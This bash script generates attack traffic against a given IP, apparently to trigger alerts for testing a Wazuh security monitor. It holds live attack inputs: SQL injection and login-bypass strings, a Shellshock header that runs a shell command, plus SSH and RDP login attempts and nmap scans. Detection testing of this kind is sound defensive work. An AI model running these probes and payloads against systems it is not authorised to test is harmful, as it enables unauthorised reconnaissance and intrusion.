#!/bin/bash

TARGET="$1"

if [[ -z "$TARGET" ]]; then
    echo "Usage: $0 <target-ip>"
    exit 1
fi

echo "Running REAL event generation against $TARGET ..."
sleep 1

###############################################
# 1. SSH brute-force simulation
###############################################
echo "[*] Triggering SSH brute failures..."
for i in {1..5}; do
    ssh -o ConnectTimeout=1 -o StrictHostKeyChecking=no \
        -o PreferredAuthentications=password \
        -o PubkeyAuthentication=no \
        bogususer@"$TARGET" "exit" 2>/dev/null
done

###############################################
# 2. Nmap scans (produces several Wazuh alerts)
###############################################
echo "[*] Running Nmap scans..."

# SYN scan
nmap -sS -Pn -T4 "$TARGET" >/dev/null 2>&1

# Version scan
nmap -sV -Pn -T4 "$TARGET" >/dev/null 2>&1

# UDP scan (few ports so it doesn't take forever)
nmap -sU -Pn -T4 --top-ports 50 "$TARGET" >/dev/null 2>&1

###############################################
# 3. HTTP malicious requests (web servers)
###############################################
echo "[*] Triggering HTTP attack requests..."
curl -s "http://$TARGET/?id=1%20UNION%20SELECT%20password%20FROM%20users" >/dev/null
curl -s -A "() { :;}; /bin/bash -c 'id'" "http://$TARGET/cgi-bin/test" >/dev/null
curl -s "http://$TARGET/login.php?user=admin'--" >/dev/null

###############################################
# 4. ICMP Ping spike
###############################################
echo "[*] Sending ICMP spike..."
ping -c 10 -i 0.1 "$TARGET" >/dev/null

###############################################
# 5. SMB / NetBIOS scans (Windows or Samba hosts)
###############################################
echo "[*] Triggering SMB probes..."
nmap --script smb-os-discovery.nse -p445 "$TARGET" >/dev/null 2>&1

###############################################
# 6. DNS flood-lite (if target runs DNS)
###############################################
echo "[*] Sending DNS queries..."
for i in {1..20}; do
    dig @$TARGET google.com >/dev/null 2>&1
done

###############################################
# 7. Optional: RDP brute hint (Windows detection)
###############################################
if nmap -p 3389 "$TARGET" | grep -q "open"; then
    echo "[*] RDP port open — performing invalid login probes..."
    for i in {1..3}; do
        timeout 5 xfreerdp +auth-only /u:wrong /p:wrong /v:$TARGET >/dev/null 2>&1
    done
fi

echo "[✓] Completed. Check your Wazuh dashboard for REAL events."

